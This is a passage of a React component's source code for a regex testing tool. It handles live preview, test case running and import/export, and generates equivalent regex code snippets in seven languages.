      highlightedText: testText,
      matchCount: 0,
      isProcessing: false
    }));
  }
}, [pattern, testText, flags, livePreview.enabled, calculateStatistics]);

 
  // Debounce effect for live preview
  useEffect(() => {
    if (debounceTimerRef.current) {
      clearTimeout(debounceTimerRef.current);
    }

    if (livePreview.enabled && pattern && testText) {
      debounceTimerRef.current = setTimeout(updateLivePreview, 300);
    } else {
      updateLivePreview();
    }

    return () => {
      if (debounceTimerRef.current) {
        clearTimeout(debounceTimerRef.current);
      }
    };
  }, [updateLivePreview]);

  // Toggle live preview
  const toggleLivePreview = () => {
    setLivePreview(prev => ({
      ...prev,
      enabled: !prev.enabled
    }));
  };

  // Enhanced Test Cases Functions
  const addTestCase = () => {
    const newTestCase = {
      id: Date.now() + Math.random(),
      text: '',
      shouldMatch: true,
      actualMatch: null,
      passed: null,
      error: null,
      matches: [],
      executionTime: null
    };
    setTestCases(prev => [...prev, newTestCase]);
  };

  const updateTestCase = (id, field, value) => {
    setTestCases(prev => 
      prev.map(testCase => 
        testCase.id === id 
          ? { ...testCase, [field]: value, actualMatch: null, passed: null, error: null, matches: [], executionTime: null }
          : testCase
      )
    );
  };

  const removeTestCase = (id) => {
    setTestCases(prev => prev.filter(testCase => testCase.id !== id));
  };

  const clearAllTestCases = () => {
    setTestCases([]);
    setTestResults({
      total: 0,
      passed: 0,
      failed: 0,
      successRate: 0
    });
  };

  const runSingleTest = (testCase) => {
    if (!pattern) {
      setError('Please enter a regex pattern first');
      return null;
    }

    try {
      const startTime = performance.now();
      const flagString = getFlagString();
      const regex = new RegExp(pattern, flagString);
      
      // Test for match
      const matches = regex.test(testCase.text);
      
      // Get all matches for detailed results
      const detailedMatches = [];
      if (flags.global) {
        let match;
        const testRegex = new RegExp(pattern, flagString);
        while ((match = testRegex.exec(testCase.text)) !== null) {
          detailedMatches.push({
            match: match[0],
            index: match.index,
            groups: match.slice(1)
          });
        }
      } else {
        const match = regex.exec(testCase.text);
        if (match) {
          detailedMatches.push({
            match: match[0],
            index: match.index,
            groups: match.slice(1)
          });
        }
      }

      const executionTime = performance.now() - startTime;
      const passed = matches === testCase.shouldMatch;

      return {
        ...testCase,
        actualMatch: matches,
        passed,
        error: null,
        matches: detailedMatches,
        executionTime
      };
    } catch (err) {
      return {
        ...testCase,
        actualMatch: null,
        passed: false,
        error: err.message,
        matches: [],
        executionTime: null
      };
    }
  };

  const runAllTestCases = async () => {
    if (!pattern) {
      setError('Please enter a regex pattern first');
      return;
    }

    if (testCases.length === 0) {
      setError('No test cases to run. Add some test cases first.');
      return;
    }

    setIsTesting(true);
    setError('');

    // Run tests with a small delay to show progress
    const results = [];
    for (let i = 0; i < testCases.length; i++) {
      const result = runSingleTest(testCases[i]);
      if (result) {
        results.push(result);
        // Update progress in real-time
        setTestCases(prev => prev.map((tc, index) => 
          index <= i ? results[index] : tc
        ));
        
        // Small delay for visual feedback
        await new Promise(resolve => setTimeout(resolve, 50));
      }
    }

    setTestCases(results);
    
    // Calculate summary
    const passedCount = results.filter(tc => tc.passed).length;
    const totalCount = results.length;
    const newTestResults = {
      total: totalCount,
      passed: passedCount,
      failed: totalCount - passedCount,
      successRate: totalCount > 0 ? Math.round((passedCount / totalCount) * 100) : 0
    };
    
    setTestResults(newTestResults);
    setIsTesting(false);

    // Show success message for perfect score
    if (passedCount === totalCount && totalCount > 0) {
      setError(`🎉 All tests passed! ${passedCount}/${totalCount} test cases succeeded.`);
    }
  };

  // Bulk Operations
  const importBulkTestCases = () => {
    if (!bulkTestInput.trim()) {
      setError('Please enter some test cases to import');
      return;
    }

    const lines = bulkTestInput.split('\n').filter(line => line.trim());
    const newTestCases = lines.map((line, index) => ({
      id: Date.now() + index,
      text: line.trim(),
      shouldMatch: true,
      actualMatch: null,
      passed: null,
      error: null,
      matches: [],
      executionTime: null
    }));

    setTestCases(prev => [...prev, ...newTestCases]);
    setBulkTestInput('');
    setError(`✅ Imported ${newTestCases.length} test cases`);
  };

  const exportTestCases = () => {
    if (testCases.length === 0) {
      setError('No test cases to export');
      return;
    }

    const testCaseData = testCases.map(tc => ({
      text: tc.text,
      shouldMatch: tc.shouldMatch,
      expectedResult: tc.shouldMatch ? 'match' : 'not match'
    }));
    
    const blob = new Blob([JSON.stringify(testCaseData, null, 2)], { 
      type: 'application/json' 
    });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `regex-test-cases-${new Date().toISOString().split('T')[0]}.json`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  const importTestCasesFromFile = (event) => {
    const file = event.target.files[0];
    if (!file) return;

    const reader = new FileReader();
    reader.onload = (e) => {
      try {
        const importedData = JSON.parse(e.target.result);
        const newTestCases = importedData.map((item, index) => ({
          id: Date.now() + index,
          text: item.text,
          shouldMatch: item.shouldMatch !== undefined ? item.shouldMatch : true,
          actualMatch: null,
          passed: null,
          error: null,
      matches: [],
      executionTime: null
    }));
        setTestCases(prev => [...prev, ...newTestCases]);
        setError(`✅ Imported ${newTestCases.length} test cases from file`);
      } catch (err) {
        setError('❌ Invalid test cases file format. Please use JSON format.');
      }
    };
    reader.readAsText(file);
    // Reset file input
    event.target.value = '';
  };

  // Quick batch validation
  const quickBatchValidate = () => {
    if (!bulkTestInput.trim()) {
      setError('Please enter some text to validate');
      return;
    }

    if (!pattern) {
      setError('Please enter a regex pattern first');
      return;
    }

    try {
      const lines = bulkTestInput.split('\n').filter(line => line.trim());
      const flagString = getFlagString();
      const regex = new RegExp(pattern, flagString);
      
      const results = lines.map((line, index) => {
        const matches = regex.test(line);
        return {
          text: line,
          matches,
          index: index + 1
        };
      });

      const matchedCount = results.filter(r => r.matches).length;
      setError(`✅ Batch validation complete: ${matchedCount}/${results.length} lines matched`);
      
      // Create test cases from results
      const newTestCases = results.map((result, index) => ({
        id: Date.now() + index,
        text: result.text,
        shouldMatch: true,
        actualMatch: result.matches,
        passed: result.matches === true,
        error: null,
        matches: [],
        executionTime: null
      }));
      
      setTestCases(prev => [...prev, ...newTestCases]);
      
    } catch (err) {
      setError(`❌ Invalid regex pattern: ${err.message}`);
    }
  };

  // Sample test suite templates
  const loadSampleTestSuite = (type) => {
    const sampleSuites = {
      email: [
        { text: 'user@example.com', shouldMatch: true },
        { text: 'invalid.email', shouldMatch: false },
        { text: 'test@domain.co.uk', shouldMatch: true },
        { text: 'user@localhost', shouldMatch: false },
        { text: 'user.name+tag@example.org', shouldMatch: true }
      ],
      phone: [
        { text: '123-456-7890', shouldMatch: true },
        { text: '(123) 456-7890', shouldMatch: true },
        { text: '123.456.7890', shouldMatch: true },
        { text: '1234567890', shouldMatch: true },
        { text: '123-45-6789', shouldMatch: false }
      ],
      url: [
        { text: 'https://www.example.com', shouldMatch: true },
        { text: 'http://example.com/path', shouldMatch: true },
        { text: 'www.example.com', shouldMatch: false },
        { text: 'ftp://example.com', shouldMatch: false },
        { text: 'https://example.com:8080/path?query=string', shouldMatch: true }
      ]
    };

    const suite = sampleSuites[type];
    if (suite) {
      const newTestCases = suite.map((item, index) => ({
        id: Date.now() + index,
        ...item,
        actualMatch: null,
        passed: null,
        error: null,
        matches: [],
        executionTime: null
      }));
      setTestCases(newTestCases);
      setError(`✅ Loaded ${suite.length} sample test cases for ${type} validation`);
    }
  };

  // Existing functions
  const getFlagString = () => {
    let flagString = '';
    if (flags.global) flagString += 'g';
    if (flags.caseInsensitive) flagString += 'i';
    if (flags.multiline) flagString += 'm';
    if (flags.dotAll) flagString += 's';
    return flagString;
  };

  const handlePatternChange = (e) => {
    setPattern(e.target.value);
    // Reset test case results when pattern changes
    setTestCases(prev => prev.map(tc => ({ 
      ...tc, 
      actualMatch: null, 
      passed: null, 
      error: null,
      matches: [],
      executionTime: null 
    })));
    setTestResults({
      total: 0,
      passed: 0,
      failed: 0,
      successRate: 0
    });
  };

  const handleTestTextChange = (e) => {
    setTestText(e.target.value);
  };

  const handleFlagChange = (flagName) => {
    setFlags(prev => ({
      ...prev,
      [flagName]: !prev[flagName]
    }));
  };

  const testRegex = () => {
  setError('');
  setMatches([]);

  if (!pattern) {
    setError('Please enter a regex pattern');
    return;
  }

  try {
    const startTime = performance.now();
    const flagString = getFlagString();
    const regex = new RegExp(pattern, flagString);
    const matchesArray = [];
    
    if (flags.global) {
      let match;
      while ((match = regex.exec(testText)) !== null) {
        matchesArray.push({
          match: match[0],
          index: match.index,
          groups: match.slice(1),
          length: match[0].length
        });
      }
    } else {
      const match = regex.exec(testText);
      if (match) {
        matchesArray.push({
          match: match[0],
          index: match.index,
          groups: match.slice(1),
          length: match[0].length
        });
      }
    }

    const executionTime = performance.now() - startTime;
    
    // Calculate statistics
    const stats = calculateStatistics(matchesArray, testText, pattern, executionTime);
    setMatchStats(stats);
    
    // Update real-time stats
    if (realTimeStats.isMonitoring) {
      const newRealTimeStats = calculateRealTimeStats(matchesArray, realTimeStats);
      setRealTimeStats(prev => ({ ...prev, ...newRealTimeStats }));
    }

    setMatches(matchesArray);
  } catch (err) {
    setError(`Invalid regex pattern: ${err.message}`);
  }
};

  const generateExplanation = () => {
    if (!pattern) {
      setExplanation('Enter a regex pattern to see explanation');
      return;
    }

    const explanations = {
      '^': 'Matches the start of a string',
      '$': 'Matches the end of a string',
      '.': 'Matches any single character except newline',
      '\\d': 'Matches any digit (0-9)',
      '\\D': 'Matches any non-digit character',
      '\\w': 'Matches any word character (a-z, A-Z, 0-9, _)',
      '\\W': 'Matches any non-word character',
      '\\s': 'Matches any whitespace character',
      '\\S': 'Matches any non-whitespace character',
      '[]': 'Character class - matches any one of the characters inside',
      '[^]': 'Negated character class - matches any character not inside',
      '*': 'Matches 0 or more of the preceding element',
      '+': 'Matches 1 or more of the preceding element',
      '?': 'Matches 0 or 1 of the preceding element',
      '{n}': 'Matches exactly n occurrences',
      '{n,}': 'Matches n or more occurrences',
      '{n,m}': 'Matches between n and m occurrences',
      '|': 'Alternation - matches either the pattern before or after',
      '()': 'Capturing group',
      '(?:)': 'Non-capturing group',
      '\\b': 'Word boundary',
      '\\B': 'Non-word boundary'
    };

    let generatedExplanation = 'Pattern breakdown:\n\n';
    
    if (pattern.includes('@') && pattern.includes('.')) {
      generatedExplanation += '• This appears to be an email pattern\n';
    }
    if (pattern.includes('http')) {
      generatedExplanation += '• This appears to be a URL pattern\n';
    }
    if (pattern.includes('\\d{3}') && pattern.includes('\\d{4}')) {
      generatedExplanation += '• This appears to be a phone number pattern\n';
    }

    if (pattern.length < 50) {
      generatedExplanation += '\nCharacter analysis:\n';
      for (let i = 0; i < pattern.length; i++) {
        const char = pattern[i];
        const nextChar = pattern[i + 1];
        let charExplanation = '';
        
        switch (char) {
          case '\\':
            if (nextChar) {
              const escapeSeq = char + nextChar;
              charExplanation = explanations[escapeSeq] || `Escape sequence: ${escapeSeq}`;
              i++;
            }
            break;
          case '^':
          case '$':
          case '.':
          case '*':
          case '+':
          case '?':
          case '|':
            charExplanation = explanations[char] || `Special character: ${char}`;
            break;
          case '[':
            charExplanation = pattern[i + 1] === '^' ? explanations['[^]'] : explanations['[]'];
            break;
          case '{':
            charExplanation = 'Quantifier specification';
            break;
          case '(':
            charExplanation = pattern[i + 1] === '?' ? explanations['(?:)'] : explanations['()'];
            break;
          default:
            if (!charExplanation) {
              charExplanation = `Literal character: ${char}`;
            }
        }
        
        if (charExplanation) {
          generatedExplanation += `• "${pattern[i]}" - ${charExplanation}\n`;
        }
      }
    }

    setExplanation(generatedExplanation);
  };

  const selectPresetPattern = (preset) => {
    setPattern(preset.pattern);
    setExplanation(`Preset: ${preset.name}\n${preset.description}`);
  };

  const clearAll = () => {
    setPattern('');
    setTestText('');
    setMatches([]);
    setError('');
    setTestCases([]);
    setTestResults({
      total: 0,
      passed: 0,
      failed: 0,
      successRate: 0
    });
    setBulkTestInput('');
    setExplanation('Enter a regex pattern to see explanation');
    setLivePreview(prev => ({
      ...prev,
      highlightedText: '',
      matchCount: 0
    }));
    setSuggestions([]);
  };

  const generateCodeSnippets = useCallback(() => {
    if (!pattern) {
      setCodeSnippets({
        javascript: '',
        python: '',
        java: '',
        csharp: '',
        php: '',
        go: '',
        rust: ''
      });
      return;
    }

    const flagString = getFlagString();
    const newSnippets = {};
    newSnippets.javascript = generateJavaScriptCode(flagString, compatibility.javascript.adjustedPattern || pattern);
    newSnippets.python = generatePythonCode(flagString, compatibility.python.adjustedPattern || pattern);
    newSnippets.java = generateJavaCode(flagString, compatibility.java.adjustedPattern || pattern);
    newSnippets.csharp = generateCSharpCode(flagString, compatibility.csharp.adjustedPattern || pattern);
    newSnippets.php = generatePHPCode(flagString, compatibility.php.adjustedPattern || pattern);
    newSnippets.go = generateGoCode(flagString, compatibility.go.adjustedPattern || pattern);
    newSnippets.rust = generateRustCode(flagString, compatibility.rust.adjustedPattern || pattern);

    setCodeSnippets(newSnippets);
  }, [pattern, flags, codeOptions, generatedFunctions]);

  const generateJavaScriptCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = '';
  
  if (codeOptions.includeComments) {
    code += `/**\n * Regex Pattern: ${actualPattern}\n * Flags: ${flagString || 'none'}\n */\n\n`;
  }

  // Variable declaration
  code += `const ${codeOptions.variableName} = /${actualPattern}/${flagString};\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `// Validate if string matches pattern\n`;
    code += `function ${codeOptions.functionName}(input) {\n`;
    code += `  return ${codeOptions.variableName}.test(input);\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.find) {
    code += `// Find all matches in text\n`;
    code += `function findMatches(text) {\n`;
    if (flags.global) {
      code += `  return text.match(${codeOptions.variableName}) || [];\n`;
    } else {
      code += `  const match = text.match(${codeOptions.variableName});\n`;
      code += `  return match ? [match[0]] : [];\n`;
    }
    code += `}\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `// Replace matches with replacement string\n`;
    code += `function replaceMatches(text, replacement) {\n`;
    code += `  return text.replace(${codeOptions.variableName}, replacement);\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.split) {
    code += `// Split text using pattern\n`;
    code += `function splitByPattern(text) {\n`;
    code += `  return text.split(${codeOptions.variableName});\n`;
    code += `}\n\n`;
  }

  // Additional utility functions
  if (generatedFunctions.find && flags.global) {
    code += `// Find all matches with detailed information\n`;
    code += `function findMatchesDetailed(text) {\n`;
    code += `  const matches = [];\n`;
    code += `  let match;\n`;
    code += `  const regex = new RegExp(${codeOptions.variableName}.source, ${codeOptions.variableName}.flags);\n`;
    code += `  while ((match = regex.exec(text)) !== null) {\n`;
    code += `    matches.push({\n`;
    code += `      match: match[0],\n`;
    code += `      index: match.index,\n`;
    code += `      groups: match.slice(1)\n`;
    code += `    });\n`;
    code += `  }\n`;
    code += `  return matches;\n`;
    code += `}\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `// Example usage:\n`;
    code += `const testString = ${JSON.stringify(testText)};\n\n`;
    
    if (generatedFunctions.validate) {
      code += `console.log('Validation result:', ${codeOptions.functionName}(testString));\n`;
    }
    
    if (generatedFunctions.find) {
      code += `console.log('Matches:', findMatches(testString));\n`;
    }
    
    if (generatedFunctions.find && flags.global) {
      code += `console.log('Detailed matches:', findMatchesDetailed(testString));\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `console.log('Replaced:', replaceMatches(testString, 'REPLACEMENT'));\n`;
    }
    
    if (generatedFunctions.split) {
      code += `console.log('Split result:', splitByPattern(testString));\n`;
    }
  }

  return code;
};

const generatePythonCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = '';
  const flagsMap = {
    'g': 're.UNICODE',
    'i': 're.IGNORECASE',
    'm': 're.MULTILINE',
    's': 're.DOTALL'
  };
  
  let pyFlags = [];
  for (let flag of flagString) {
    if (flagsMap[flag]) {
      pyFlags.push(flagsMap[flag]);
    }
  }
  const flagsValue = pyFlags.length > 0 ? ` | ${pyFlags.join(' | ')}` : '0';

  if (codeOptions.includeComments) {
    code += `'''\nRegex Pattern: ${actualPattern}\nFlags: ${flagString || 'none'}\n'''\n\n`;
  }

  code += `import re\n\n`;

  // Pattern variable
  code += `${codeOptions.variableName} = re.compile(r"${actualPattern}"${flagsValue})\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `def ${codeOptions.functionName}(input_str):\n`;
    code += `    """Validate if string matches pattern"""\n`;
    code += `    return bool(${codeOptions.variableName}.search(input_str))\n\n`;
  }

  if (generatedFunctions.find) {
    code += `def find_matches(text):\n`;
    code += `    """Find all matches in text"""\n`;
    code += `    return ${codeOptions.variableName}.findall(text)\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `def replace_matches(text, replacement):\n`;
    code += `    """Replace matches with replacement string"""\n`;
    code += `    return ${codeOptions.variableName}.sub(replacement, text)\n\n`;
  }

  if (generatedFunctions.split) {
    code += `def split_by_pattern(text):\n`;
    code += `    """Split text using pattern"""\n`;
    code += `    return ${codeOptions.variableName}.split(text)\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `def find_matches_detailed(text):\n`;
    code += `    """Find all matches with detailed information"""\n`;
    code += `    matches = []\n`;
    code += `    for match in ${codeOptions.variableName}.finditer(text):\n`;
    code += `        matches.append({\n`;
    code += `            'match': match.group(),\n`;
    code += `            'start': match.start(),\n`;
    code += `            'end': match.end(),\n`;
    code += `            'groups': match.groups()\n`;
    code += `        })\n`;
    code += `    return matches\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `# Example usage:\n`;
    code += `test_string = ${JSON.stringify(testText)}\n\n`;
    
    if (generatedFunctions.validate) {
      code += `print(f"Validation result: {${codeOptions.functionName}(test_string)}")\n`;
    }
    
    if (generatedFunctions.find) {
      code += `print(f"Matches: {find_matches(test_string)}")\n`;
      code += `print(f"Detailed matches: {find_matches_detailed(test_string)}")\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `print(f"Replaced: {replace_matches(test_string, 'REPLACEMENT')}")\n`;
    }
    
    if (generatedFunctions.split) {
      code += `print(f"Split result: {split_by_pattern(test_string)}")\n`;
    }
  }

  return code;
};

const generateJavaCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = '';
  const flagsMap = {
    'i': 'Pattern.CASE_INSENSITIVE',
    'm': 'Pattern.MULTILINE',
    's': 'Pattern.DOTALL'
  };
  
  let javaFlags = [];
  for (let flag of flagString) {
    if (flagsMap[flag]) {
      javaFlags.push(flagsMap[flag]);
    }
  }
  const flagsValue = javaFlags.length > 0 ? javaFlags.join(' | ') : '0';

  if (codeOptions.includeComments) {
    code += `/**\n * Regex Pattern: ${actualPattern}\n * Flags: ${flagString || 'none'}\n */\n\n`;
  }

  code += `import java.util.regex.Pattern;\n`;
  code += `import java.util.regex.Matcher;\n`;
  code += `import java.util.ArrayList;\n`;
  code += `import java.util.List;\n\n`;
  code += `public class RegexUtils {\n\n`;

  // Pattern variable
  code += `    private static final Pattern ${codeOptions.variableName.toUpperCase()} = Pattern.compile("${actualPattern.replace(/"/g, '\\"')}", ${flagsValue});\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `    public static boolean ${codeOptions.functionName}(String input) {\n`;
    code += `        return ${codeOptions.variableName.toUpperCase()}.matcher(input).matches();\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.find) {
    code += `    public static List<String> findMatches(String text) {\n`;
    code += `        List<String> matches = new ArrayList<>();\n`;
    code += `        Matcher matcher = ${codeOptions.variableName.toUpperCase()}.matcher(text);\n`;
    code += `        while (matcher.find()) {\n`;
    code += `            matches.add(matcher.group());\n`;
    code += `        }\n`;
    code += `        return matches;\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `    public static String replaceMatches(String text, String replacement) {\n`;
    code += `        return ${codeOptions.variableName.toUpperCase()}.matcher(text).replaceAll(replacement);\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.split) {
    code += `    public static String[] splitByPattern(String text) {\n`;
    code += `        return ${codeOptions.variableName.toUpperCase()}.split(text);\n`;
    code += `    }\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `    public static List<MatchResult> findMatchesDetailed(String text) {\n`;
    code += `        List<MatchResult> matches = new ArrayList<>();\n`;
    code += `        Matcher matcher = ${codeOptions.variableName.toUpperCase()}.matcher(text);\n`;
    code += `        while (matcher.find()) {\n`;
    code += `            matches.add(matcher.toMatchResult());\n`;
    code += `        }\n`;
    code += `        return matches;\n`;
    code += `    }\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `    public static void main(String[] args) {\n`;
    code += `        String testString = "${testText.replace(/"/g, '\\"')}";\n\n`;
    
    if (generatedFunctions.validate) {
      code += `        System.out.println("Validation result: " + ${codeOptions.functionName}(testString));\n`;
    }
    
    if (generatedFunctions.find) {
      code += `        System.out.println("Matches: " + findMatches(testString));\n`;
      code += `        System.out.println("Detailed matches: " + findMatchesDetailed(testString));\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `        System.out.println("Replaced: " + replaceMatches(testString, "REPLACEMENT"));\n`;
    }
    
    if (generatedFunctions.split) {
      code += `        System.out.println("Split result: " + java.util.Arrays.toString(splitByPattern(testString)));\n`;
    }
    
    code += `    }\n`;
  }

  code += `}\n`;

  return code;
};

const generateCSharpCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = '';
  const flagsMap = {
    'i': 'RegexOptions.IgnoreCase',
    'm': 'RegexOptions.Multiline',
    's': 'RegexOptions.Singleline'
  };
  
  let csFlags = [];
  for (let flag of flagString) {
    if (flagsMap[flag]) {
      csFlags.push(flagsMap[flag]);
    }
  }
  const flagsValue = csFlags.length > 0 ? csFlags.join(' | ') : 'RegexOptions.None';

  if (codeOptions.includeComments) {
    code += `/// <summary>\n/// Regex Pattern: ${actualPattern}\n/// Flags: ${flagString || 'none'}\n/// </summary>\n\n`;
  }

  code += `using System;\n`;
  code += `using System.Text.RegularExpressions;\n`;
  code += `using System.Collections.Generic;\n\n`;
  code += `public static class RegexUtils\n{\n`;

  // Pattern variable
  code += `    private static readonly Regex ${codeOptions.variableName} = new Regex(@"${actualPattern}", ${flagsValue});\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `    public static bool ${codeOptions.functionName}(string input)\n    {\n`;
    code += `        return ${codeOptions.variableName}.IsMatch(input);\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.find) {
    code += `    public static List<string> FindMatches(string text)\n    {\n`;
    code += `        var matches = new List<string>();\n`;
    code += `        foreach (Match match in ${codeOptions.variableName}.Matches(text))\n`;
    code += `        {\n`;
    code += `            matches.Add(match.Value);\n`;
    code += `        }\n`;
    code += `        return matches;\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `    public static string ReplaceMatches(string text, string replacement)\n    {\n`;
    code += `        return ${codeOptions.variableName}.Replace(text, replacement);\n`;
    code += `    }\n\n`;
  }

  if (generatedFunctions.split) {
    code += `    public static string[] SplitByPattern(string text)\n    {\n`;
    code += `        return ${codeOptions.variableName}.Split(text);\n`;
    code += `    }\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `    public static List<Match> FindMatchesDetailed(string text)\n    {\n`;
    code += `        var matches = new List<Match>();\n`;
    code += `        var matchCollection = ${codeOptions.variableName}.Matches(text);\n`;
    code += `        foreach (Match match in matchCollection)\n`;
    code += `        {\n`;
    code += `            matches.Add(match);\n`;
    code += `        }\n`;
    code += `        return matches;\n`;
    code += `    }\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `    public static void Main()\n    {\n`;
    code += `        string testString = @"${testText.replace(/"/g, '""')}";\n\n`;
    
    if (generatedFunctions.validate) {
      code += `        Console.WriteLine($"Validation result: {${codeOptions.functionName}(testString)}");\n`;
    }
    
    if (generatedFunctions.find) {
      code += `        Console.WriteLine($"Matches: {string.Join(", ", FindMatches(testString))}");\n`;
      code += `        Console.WriteLine($"Detailed matches count: {FindMatchesDetailed(testString).Count}");\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `        Console.WriteLine($"Replaced: {ReplaceMatches(testString, "REPLACEMENT")}");\n`;
    }
    
    if (generatedFunctions.split) {
      code += `        Console.WriteLine($"Split result: {string.Join(" | ", SplitByPattern(testString))}");\n`;
    }
    
    code += `    }\n`;
  }

  code += `}\n`;

  return code;
};

const generatePHPCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = '<?php\n\n';
  
  if (codeOptions.includeComments) {
    code += `/**\n * Regex Pattern: ${actualPattern}\n * Flags: ${flagString || 'none'}\n */\n\n`;
  }

  // Pattern variable
  code += `$${codeOptions.variableName} = '/${actualPattern}/${flagString}';\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `function ${codeOptions.functionName}($input) {\n`;
    code += `    global $${codeOptions.variableName};\n`;
    code += `    return preg_match($${codeOptions.variableName}, $input) === 1;\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.find) {
    code += `function findMatches($text) {\n`;
    code += `    global $${codeOptions.variableName};\n`;
    code += `    preg_match_all($${codeOptions.variableName}, $text, $matches);\n`;
    code += `    return $matches[0] ?? [];\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `function replaceMatches($text, $replacement) {\n`;
    code += `    global $${codeOptions.variableName};\n`;
    code += `    return preg_replace($${codeOptions.variableName}, $replacement, $text);\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.split) {
    code += `function splitByPattern($text) {\n`;
    code += `    global $${codeOptions.variableName};\n`;
    code += `    return preg_split($${codeOptions.variableName}, $text);\n`;
    code += `}\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `function findMatchesDetailed($text) {\n`;
    code += `    global $${codeOptions.variableName};\n`;
    code += `    preg_match_all($${codeOptions.variableName}, $text, $matches, PREG_OFFSET_CAPTURE | PREG_SET_ORDER);\n`;
    code += `    return $matches;\n`;
    code += `}\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `// Example usage:\n`;
    code += `$testString = "${testText.replace(/"/g, '\\"')}";\n\n`;
    
    if (generatedFunctions.validate) {
      code += `echo "Validation result: " . (${codeOptions.functionName}($testString) ? 'true' : 'false') . "\\n";\n`;
    }
    
    if (generatedFunctions.find) {
      code += `echo "Matches: " . implode(', ', findMatches($testString)) . "\\n";\n`;
      code += `echo "Detailed matches: " . print_r(findMatchesDetailed($testString), true) . "\\n";\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `echo "Replaced: " . replaceMatches($testString, 'REPLACEMENT') . "\\n";\n`;
    }
    
    if (generatedFunctions.split) {
      code += `echo "Split result: " . implode(' | ', splitByPattern($testString)) . "\\n";\n`;
    }
  }

  return code;
};

const generateGoCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = 'package main\n\n';
  code += `import (\n    "fmt"\n    "regexp"\n)\n\n`;
  
  if (codeOptions.includeComments) {
    code += `// Regex Pattern: ${actualPattern}\n// Flags: ${flagString || 'none'}\n\n`;
  }

  // Pattern variable
  code += `var ${codeOptions.variableName} = regexp.MustCompile(\`${actualPattern}\`)\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `func ${codeOptions.functionName}(input string) bool {\n`;
    code += `    return ${codeOptions.variableName}.MatchString(input)\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.find) {
    code += `func findMatches(text string) []string {\n`;
    code += `    return ${codeOptions.variableName}.FindAllString(text, -1)\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.replace) {
    code += `func replaceMatches(text, replacement string) string {\n`;
    code += `    return ${codeOptions.variableName}.ReplaceAllString(text, replacement)\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.split) {
    code += `func splitByPattern(text string) []string {\n`;
    code += `    return ${codeOptions.variableName}.Split(text, -1)\n`;
    code += `}\n\n`;
  }

  // Additional utility function for detailed matches
  if (generatedFunctions.find) {
    code += `func findMatchesDetailed(text string) [][]int {\n`;
    code += `    return ${codeOptions.variableName}.FindAllStringIndex(text, -1)\n`;
    code += `}\n\n`;
  }

  // Example usage
  if (codeOptions.includeExample && testText) {
    code += `func main() {\n`;
    code += `    testString := "${testText}"\n\n`;
    
    if (generatedFunctions.validate) {
      code += `    fmt.Printf("Validation result: %t\\n", ${codeOptions.functionName}(testString))\n`;
    }
    
    if (generatedFunctions.find) {
      code += `    fmt.Printf("Matches: %v\\n", findMatches(testString))\n`;
      code += `    fmt.Printf("Detailed matches (indices): %v\\n", findMatchesDetailed(testString))\n`;
    }
    
    if (generatedFunctions.replace) {
      code += `    fmt.Printf("Replaced: %s\\n", replaceMatches(testString, "REPLACEMENT"))\n`;
    }
    
    if (generatedFunctions.split) {
      code += `    fmt.Printf("Split result: %v\\n", splitByPattern(testString))\n`;
    }
    
    code += `}\n`;
  }

  return code;
};

const generateRustCode = (flagString, adjustedPattern = null) => {
  const actualPattern = adjustedPattern || pattern;
  let code = 'use regex::Regex;\n\n';
  
  if (codeOptions.includeComments) {
    code += `// Regex Pattern: ${actualPattern}\n// Flags: ${flagString || 'none'}\n\n`;
  }

  // Pattern variable
  code += `lazy_static! {\n`;
  code += `    static ref ${codeOptions.variableName.toUpperCase()}: Regex = Regex::new(r"${actualPattern}").unwrap();\n`;
  code += `}\n\n`;

  // Functions
  if (generatedFunctions.validate) {
    code += `pub fn ${codeOptions.functionName}(input: &str) -> bool {\n`;
    code += `    ${codeOptions.variableName.toUpperCase()}.is_match(input)\n`;
    code += `}\n\n`;
  }

  if (generatedFunctions.find) {
